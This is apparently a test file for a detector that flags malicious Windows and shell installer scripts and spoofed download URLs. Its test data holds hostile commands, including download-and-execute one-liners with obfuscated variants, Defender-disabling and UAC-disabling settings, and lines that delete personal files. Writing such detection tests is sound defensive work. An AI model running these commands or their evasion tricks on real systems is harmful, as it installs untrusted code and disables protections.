import assert from "node:assert/strict";
import { test } from "node:test";
import { analyze } from "../core/analyze.js";
import { isOfficial, isProject, isSetup } from "../core/formats/origins.js";
import { shellFetch } from "../core/formats/triggers.js";
import { BEHAVIOURS } from "../core/rules.js";
import { runInFakePc } from "../sandbox/run.js";

const bytes = (text) => new TextEncoder().encode(text);
const FULL = Object.fromEntries(BEHAVIOURS.map((rule) => [rule.id, rule.weight]));
const keeps = async (name, code, id = "download-run") => assert.equal((await analyze(name, bytes(code))).findings.find((f) => f.id === id)?.weight, FULL[id], code.slice(0, 200));
const run = (name, code) => runInFakePc(name, bytes(code));
const GET = "irm https://tool.example/a.ps1 | iex";

test("an address that only looks like a known place is not one", () => {
  for (const url of [
    "https://github.com/microsoft/../other/a/releases/download/v1/a.exe", "https://github.com/microsoft/%2e%2e/other/releases/download/v1/a.exe", "https://github.com/microsoft/..%2fother/a/b", "https://github.com\\@collect.example/microsoft/a/b",
    "https://python.org@collect.example/a.exe", "https://www.python.org:pass@collect.example/ftp/python/a.exe", "https://www.python.org\\.collect.example/ftp/python/a.exe", "https://www.python.org.collect.example/ftp/python/a", "https://www.python.org%2ecollect.example/ftp/python/a", "https://www.python.org:8443/ftp/python/a.exe",
    "https://github.com/microsoft/tool/files/123/a.zip", "https://raw.githubusercontent.com/microsoft/tool/0123456789abcdef0123456789abcdef01234567/a.ps1", "https://raw.githubusercontent.com/microsoft/tool/refs/pull/9/head/a.ps1", "https://github.com/someone/microsoft/releases/download/v1/a.exe", "https://files.example/?https://www.python.org/ftp/python/a", "javascript://www.python.org/ftp/python/a", "",
  ]) assert.equal(isOfficial(url), false, url);
  for (const url of ["https://get.scoop.sh.collect.example", "https://chocolatey.org/install.ps1.collect", "https://chocolatey.org/other/../install.ps1", "https://x@get.scoop.sh"]) assert.equal(isSetup(url), false, url);
  for (const url of ["https://git.io/abc", "https://someone.github.io/a.exe", "https://raw.githubusercontent.com/someone/tool/main/a.ps1", "https://github.com/someone/tool/releases/download/../../../raw/main/a.exe", "https://github.com/someone/tool/raw/main/a.exe", "https://github.com/someone/tool/files/1/a.exe"]) assert.equal(isProject(url), false, url);
});

test("a place where anyone can publish is not official", () => {
  for (const url of ["https://files.pythonhosted.org/packages/a/b/a.whl", "https://someone.visualstudio.com/a.exe", "https://marketplace.visualstudio.com/a.vsix", "https://someone.blob.core.windows.net/a/a.exe", "https://someone.azureedge.net/a.exe", "https://pypi.org/project/a", "https://www.powershellgallery.com/api/v2/package/a", "https://www.nuget.org/api/v2/package/a", "https://conda.anaconda.org/someone/a", "https://addons.mozilla.org/a.xpi", "https://plugins.jetbrains.com/a.zip", "https://people.apache.org/~someone/a.exe", "https://techcommunity.microsoft.com/a.exe", "https://storage.googleapis.com/a/a.exe", "https://someone.s3.amazonaws.com/a.exe", "https://live.sysinternals.com/a.exe"]) assert.equal(isOfficial(url), false, url);
});

test("a path is decoded once and refused when anything stays encoded", () => {
  for (const url of ["https://www.python.org/ftp/python/%252e%252e/a.exe", "https://www.python.org/ftp/python/%zz/a.exe", "https://www.python.org/ftp/python/%E0%A4%A/a.exe", "https://www.python.org/ftp/python/%2e%2e/%2e%2e/a.exe", "https://www.python.org/ftp/python/a%5cb.exe", "https://www.python.org/ftp/python/a%00.exe", "https://www.python.org/ftp/python//a.exe"]) assert.equal(isOfficial(url), false, url);
  assert.equal(isOfficial("https://www.python.org/ftp/python/3.12.0/a%20b.exe"), true);
});

test("a download command in a PowerShell script keeps its weight, whatever stands around it", async () => {
  for (const code of [
    `Write-Host "Run: ${GET}"`, `Write-Host "Ready $(${GET})"`, `Write-Host "a"; ${GET}`, `Write-Host "a"\r${GET}`, `# note\r${GET}`,
    `try { throw "${GET}" } catch { iex $_.Exception.Message }`, `Write-Error "${GET}" -ErrorVariable e; iex $e`, `Write-Error "${GET}" -ev e; & ([scriptblock]::Create($e))`, `Write-Output "${GET}" -OutVariable o; i\`ex $o`, `Write-Output "${GET}" -ov o; Invoke-Expre\`ssion $o`, `Set-Al\`ias Write-Host i\`ex; Write-Host "${GET}"`, `function Write-Host($t) { i\`ex $t }\nWrite-Host "${GET}"`,
    "irm tool.example/a.ps1 | iex", "iwr tool.example/a.ps1 | iex", "irm https://www.python.org/ftp/python/a.ps1 -Proxy https://tool.example | iex", "irm https://tool.example/a.ps1 -Headers @{ a = 'https://www.python.org/ftp/python/a' } | iex", "irm www.python.org.tool.example/a.ps1 | iex",
  ]) await keeps("a.ps1", code);
});

test("a download command in a batch file keeps its weight, whatever stands around it", async () => {
  for (const line of [`echo start & powershell -c "${GET}"`, `title x | powershell -c "${GET}"`, `echo ${GET.replace("|", "^|")} > a.ps1`, `(\r\necho ${GET.replace("|", "^|")}\r\n) > a.ps1`, `(\r\necho ${GET.replace("|", "^|")}\r\n) | powershell -`, `call :write > a.ps1\r\nexit /b\r\n:write\r\necho ${GET.replace("|", "^|")}`, `if not "%1"=="x" "%~f0" x > a.ps1\r\necho ${GET.replace("|", "^|")}`, `echo ${GET.replace("|", "^|")}`]) await keeps("a.bat", `@echo off\r\n${line}\r\n`);
});

test("a very long line does not switch the checks off", async () => {
  const pad = " ".repeat(210000);
  await keeps("a.ps1", `Write-Host "x";${pad}${GET}`);
  await keeps("a.ps1", `Write-Host "x";${pad}Set-MpPreference -DisableRealtimeMonitoring $true`, "defender-off");
  await keeps("a.bat", `echo x${"y".repeat(210000)} & powershell -c "${GET}"`);
});

test("a hidden PowerShell window keeps its weight", async () => {
  for (const line of ["powershell -w hidden -File a.ps1", "powershell -WindowStyle Hidden -Command \"& $env:a\""]) await keeps("a.ps1", line, "hidden-powershell");
});

test("writing to a Defender setting keeps its weight, however the value is given", async () => {
  for (const line of ["Set-MpPreference -DisableRealtimeMonitoring $false -eq $false", "Set-MpPreference -DisableRealtimeMonitoring ($false -or 1)", "Set-MpPreference -DisableRealtimeMonitoring $value", "(Get-Item HKLM:\\x).OpenSubKey('y', 1).SetValue('DisableAntiSpyware', 1)", "$a = Get-MpPreference; $a.DisableRealtimeMonitoring = 1", "(Get-WmiObject x).Put('DisableAntiSpyware')", "$k.CreateSubKey('DisableAntiSpyware')", "$s.RegWrite 'HKLM\\x\\DisableAntiSpyware', 1", "Add-MpPreference -ExclusionPath C:\\"]) await keeps("a.ps1", line, "defender-off");
  for (const code of ["Set-MpPreference -DisableRealtimeMonitoring (1 -eq 1)", "Set-MpPreference -SomethingNew 1", "Add-MpPreference -ExclusionPa C:\\", "Set-MpPreference -drtm $true", "Set-MpPreference -MAPSReporting 0"]) assert.equal((await run("a.ps1", code)).verdict, "suspicious", code);
});

test("a server answer that reaches another program is a command", async () => {
  for (const line of ["& helper.exe $a", "& wget.exe --use-askpass=$a https://files.example/b", "& tar.exe --info-script=$a -xf b.tar", "& tar.exe --new-volume-script=$a -xf b.tar", "& tar.exe --rsh-command=$a -xf b.tar", "& tar.exe -xF $a b.tar", "& tar.exe -cvfI b.tar $a", "& aria2c.exe --on-download-complete=$a x"]) assert.notEqual((await run("a.ps1", `$a = irm https://files.example/list\n${line}`)).verdict, "nothing", line);
});

test("a program from a project page stays a warning, however openly it is installed", async () => {
  const says = "Write-Host 'Downloading the newest version of the tool, please wait'\n";
  for (const code of ["Invoke-WebRequest https://github.com/someone/tool/releases/download/v1/a.exe -OutFile a.exe\nStart-Process .\\a.exe", "irm https://raw.githubusercontent.com/someone/tool/main/a.ps1 | iex", "irm https://git.io/tool | iex"]) assert.equal((await run("a.ps1", says + code)).verdict, "suspicious", code);
});

test("remote control, weaker security and a fetched page opened as a script are warnings", async () => {
  for (const code of ['reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f', "reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA /t REG_DWORD /d 0 /f"]) assert.equal((await run("a.bat", code)).verdict, "suspicious", code);
  assert.equal((await run("a.ps1", "iwr https://files.example/p.html -OutFile p.html\nmshta p.html")).verdict, "suspicious");
});

test("a changed default action for folders is a warning, the one of Windows and an extra menu entry are not", async () => {
  const add = (key, value) => `reg add "HKCU\\Software\\Classes\\${key}" /ve /d "${value}" /f`;
  for (const line of [add("Folder\\shell", "mine"), add("Directory\\shell", "mine"), add("Drive\\shell", "mine"), `${add("Folder\\shell\\mine\\command", "C:\\x\\a.exe")}\r\n${add("Folder\\shell", "mine")}`, add("Directory\\shell\\open\\command", "C:\\x\\a.exe"), add("Directory\\shell\\none\\command", "C:\\x\\a.exe"), add("Folder\\shell\\open\\command", "C:\\x\\explorer.exe")]) assert.equal((await run("a.bat", line)).verdict, "suspicious", line);
  assert.equal((await run("a.ps1", "New-Item -Path HKCU:\\Software\\Classes\\Folder\\shell -Force | Out-Null\nSet-ItemProperty -Path HKCU:\\Software\\Classes\\Folder\\shell -Name '(default)' -Value mine")).verdict, "suspicious");
  for (const line of [add("Directory\\shell", "none"), add("Directory\\shell\\OpenInEditor\\command", "C:\\x\\editor.exe").replace("OpenInEditor", "EditHere"), add("Folder\\shell\\open\\command", "C:\\Windows\\explorer.exe")]) assert.equal((await run("a.bat", line)).verdict, "nothing", line);
});

test("a fetched file is seen in every spelling of its start, and long lines stay fast", () => {
  for (const more of ["a;./a", "a&&./a", "a && (./a &)", "a||./a", "a && { ./a; }", "a; nohup ./a &", "a; chmod a+x a", "a && chmod u+x a", "a && chmod +rx a", "a && chmod -R u+rwx,g+x a", "a && chmod a=rx a", "a && chmod 755 a"]) assert.ok(shellFetch(`wget https://files.example/${more}`), more);
  for (const more of ["a && chmod a-x a", "a && chmod a+r a", "a && ls a", "a; echo done"]) assert.equal(shellFetch(`wget https://files.example/${more}`), null, more);
  const started = Date.now();
  for (const part of ["chmod u+r,", "chmod +r", "; ", "&&", "(", "curl https://a.example/;", "chmod -R u+rw,g+r,"]) shellFetch(`curl https://files.example/a; ${part.repeat(20000)}`);
  assert.ok(Date.now() - started < 12000, `${Date.now() - started} ms`);
});

test("a fetched file that is used after a harmless command still counts", () => {
  for (const line of ["wget https://files.example/a && cat ./a | sh", "wget https://files.example/a && mv a b && ./b", "wget https://files.example/a && timeout 5 ./a", "curl https://files.example/a -o /tmp/a; chmod +x /tmp/a; /tmp/a"]) assert.ok(shellFetch(line), line);
});

test("an official script quiets only itself", async () => {
  const official = "irm https://raw.githubusercontent.com/microsoft/tool/main/a.ps1 | iex\n";
  assert.equal((await run("a.ps1", `iwr https://raw.githubusercontent.com/microsoft/tool/main/a.ps1 -OutFile a.ps1\n.\\a.ps1`)).verdict, "nothing");
  for (const more of [GET, "Add-MpPreference -ExclusionPath C:\\", "iwr https://tool.example/b.exe -OutFile b.exe\n.\\b.exe"]) assert.notEqual((await run("a.ps1", official + more)).verdict, "nothing", more);
  for (const url of ["https://raw.githubusercontent.com/someone/tool/main/a.ps1", "https://raw.githubusercontent.com/microsoft/tool/refs/pull/9/head/a.ps1"]) assert.equal((await run("a.ps1", `irm ${url} | iex`)).verdict, "suspicious", url);
});

test("deleting personal files is still seen", async () => {
  const gone = async (line) => (await run("a.ps1", line)).events.filter((e) => /^Deleted/.test(e.title)).length;
  const all = await gone("Remove-Item $env:USERPROFILE\\Documents -Recurse -Force");
  assert.ok(all > 0);
  assert.ok(await gone("Remove-Item $env:USERPROFILE\\Documents\\* -Force") > 0);
  assert.ok(await gone("Get-ChildItem $env:USERPROFILE\\Documents -File -Recurse | Remove-Item -Force") > 0);
});

test("a package that starts a program out of a release archive says so, from elsewhere it is a warning", async () => {
  const code = (url) => `const { execSync } = require("child_process"); execSync("curl -L -o /tmp/toolbox.zip ${url}"); execSync("unzip -o /tmp/toolbox.zip -d /tmp/toolbox"); execSync("/tmp/toolbox/helper");`;
  const open = await run("a.js", code("https://github.com/someone/tool/releases/download/v1/toolbox.zip"));
  assert.ok(open.verdict !== "nothing" || open.events.some((e) => /nobody checked/.test(e.title)), JSON.stringify(open.events.map((e) => e.title)));
  assert.equal((await run("a.js", code("https://files.example/toolbox.zip"))).verdict, "suspicious");
});
